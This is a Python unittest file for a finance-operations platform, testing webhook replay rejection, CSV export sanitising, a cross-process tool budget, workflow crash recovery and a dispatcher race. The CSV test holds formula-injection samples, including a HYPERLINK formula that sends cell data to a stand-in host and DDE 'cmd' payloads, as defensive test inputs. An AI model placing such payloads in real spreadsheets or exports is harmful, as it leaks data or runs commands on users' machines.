"""Platform items that were open in the first catalogue pass: T6, T16, r10 (tool budget per process),
the in-memory model handle of ReconcileFolder, and the dispatcher attempts race."""

import csv
import os
import subprocess
import sys
import tempfile
import textwrap
import threading
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from finops_helpers import KIT, T, fresh, inv, pay  # noqa: E402

from finops.agents import ToolError  # noqa: E402
from finops.app import Platform  # noqa: E402
from finops.connectors import webhook  # noqa: E402
from finops.export import csv_safe, write_csv  # noqa: E402
from finops.policy import Principal  # noqa: E402


class WebhookReplay(unittest.TestCase):
    def test_T6_replay_inside_the_window_is_refused_at_the_signature_layer(self):
        p = fresh()
        secret, now = b"s3cret", 1_800_000_000
        body = b'{"id":"evt_1","type":"payment.settled","data":{}}'
        h = {"X-Timestamp": str(now), "X-Signature": webhook.sign(secret, now, body)}
        webhook.verify(secret, h, body, now=now, store=p.store)
        with self.assertRaises(webhook.SignatureError):
            webhook.verify(secret, h, body, now=now + 10, store=p.store)          # byte-identical replay
        body2 = b'{"id":"evt_2","type":"payment.settled","data":{}}'
        h2 = {"X-Timestamp": str(now), "X-Signature": webhook.sign(secret, now, body2)}
        webhook.verify(secret, h2, body2, now=now + 10, store=p.store)          # a different event is fine
        # the cache is pruned: it cannot grow without bound
        webhook.verify(secret, {"X-Timestamp": str(now + 5000), "X-Signature": webhook.sign(secret, now + 5000, body)},
                       body, now=now + 5000, store=p.store)
        self.assertEqual(p.store.q1("SELECT COUNT(*) FROM webhook_seen")[0], 1)


class CsvInjection(unittest.TestCase):
    def test_T16_cells_that_a_spreadsheet_would_execute_are_neutralised(self):
        for evil in ('=HYPERLINK("http://x.example/?a="&A1,"click")', "+cmd|' /C calc'!A0", "-2+3", "@SUM(A1:A9)",
                     "\t=1", "＝1+1"):
            self.assertTrue(str(csv_safe(evil)).startswith("'"), evil)
        self.assertEqual(csv_safe(-125.5), -125.5)                   # numbers stay numbers
        self.assertEqual(csv_safe("NEFT CR KAVERI"), "NEFT CR KAVERI")
        path = os.path.join(tempfile.mkdtemp(), "q.csv")
        write_csv(path, ["txn", "description"], [["B1", "=cmd|'/c calc'!A1"]])
        rows = list(csv.reader(open(path, encoding="utf-8")))
        self.assertEqual(rows[1][1], "'=cmd|'/c calc'!A1")


TOOL_SCRIPT = textwrap.dedent("""
    import sys; sys.path.insert(0, {kit!r})
    from finops.app import Platform
    from finops.agents import ToolError
    from finops.policy import Principal
    p = Platform({db!r})
    a = Principal("agent:shared", "agent", "t1", frozenset({{"read"}}), model="m")
    ok = 0
    for _ in range(30):
        try:
            p.tools.invoke(a, "get_invoice", {{"invoice_id": "I1"}}, budget_calls=50)
            ok += 1
        except ToolError:
            pass
    print(ok)
""")


class SharedToolBudget(unittest.TestCase):
    def test_r10_budget_is_shared_across_processes(self):
        p = fresh()
        inv(p, "I1", 100_00)
        db = p.store.path
        procs = [subprocess.Popen([sys.executable, "-c", TOOL_SCRIPT.format(kit=KIT, db=db)],
                                  stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True) for _ in range(3)]
        oks = []
        for pr in procs:
            out, err = pr.communicate(timeout=300)
            self.assertEqual(pr.returncode, 0, err[-1500:])
            oks.append(int(out.strip().splitlines()[-1]))
        self.assertEqual(sum(oks), 50)                     # 90 attempts, one budget of 50, never 3 x 50
        a = Principal("agent:shared", "agent", T, frozenset({"read"}), model="m")
        with self.assertRaises(ToolError):
            p.tools.invoke(a, "get_invoice", {"invoice_id": "I1"}, budget_calls=50)


RESUME_SCRIPT = textwrap.dedent("""
    import sys; sys.path.insert(0, {kit!r})
    from finops.app import Platform
    p = Platform({db!r}, worker_id='doomed', lease_s=0.5)
    p.workflows['reconcile_folder'].crash_after = 'ingest'
    rid = p.engine.start('t1', 'reconcile_folder', {{'folder': {folder!r}, 'prices': {{}}, 'llm_name': 'scanner'}},
                         run_id='batch-llm')
    try:
        p.engine.run(rid)
    except SystemExit:
        import os; os._exit(17)
""")


class ModelHandleSurvivesRestart(unittest.TestCase):
    def _crash(self):
        db = os.path.join(tempfile.mkdtemp(), "c.db")
        folder = os.path.join(KIT, "data")
        r = subprocess.run([sys.executable, "-c", RESUME_SCRIPT.format(kit=KIT, db=db, folder=folder)],
                           capture_output=True, text=True, timeout=300)
        self.assertEqual(r.returncode, 17, r.stderr[-1500:])
        time.sleep(0.6)
        return db

    def test_resumed_workflow_finds_the_model_by_name(self):
        class Counting:
            spent_usd, calls = 0.0, 0

            def complete(self, *a, **k):
                Counting.calls += 1
                return ""
        db = self._crash()
        p = Platform(db, worker_id="survivor")
        p.register_llm("scanner", Counting())
        self.assertEqual(p.engine.recover(), [("batch-llm", "completed")])
        out = p.store.q1("SELECT output FROM workflow_steps WHERE run_id='batch-llm' AND step='reconcile'")[0]
        self.assertIn('"llm": "scanner"', out)
        self.assertGreater(Counting.calls, 0)          # the survivor really used the model

    def test_missing_model_is_reported_not_silently_dropped(self):
        db = self._crash()
        p = Platform(db, worker_id="survivor")
        self.assertEqual(p.engine.recover(), [("batch-llm", "completed")])
        out = p.store.q1("SELECT output FROM workflow_steps WHERE run_id='batch-llm' AND step='reconcile'")[0]
        self.assertIn("unavailable: scanner", out)


class DispatcherRace(unittest.TestCase):
    def test_concurrent_dispatchers_never_lose_an_attempt(self):
        p = fresh()
        pay(p, "P1", 100_00)
        calls, lock = [0], threading.Lock()

        def failing(conn, env):
            with lock:
                calls[0] += 1
            time.sleep(0.05)
            raise RuntimeError("downstream down")

        from finops.messaging import Dispatcher

        def worker():
            d = Dispatcher(p.store, max_attempts=50)
            d.subscribe("crm", failing)
            for _ in range(3):
                d.run_once()
        ts = [threading.Thread(target=worker) for _ in range(4)]
        [t.start() for t in ts]
        [t.join() for t in ts]
        attempts = {r[0]: r[1] for r in p.store.q("SELECT event_id, attempts FROM outbox")}
        # every failed delivery is counted exactly once (before: stale read-modify-write lost increments)
        self.assertEqual(sum(attempts.values()), calls[0])


if __name__ == "__main__":
    unittest.main()
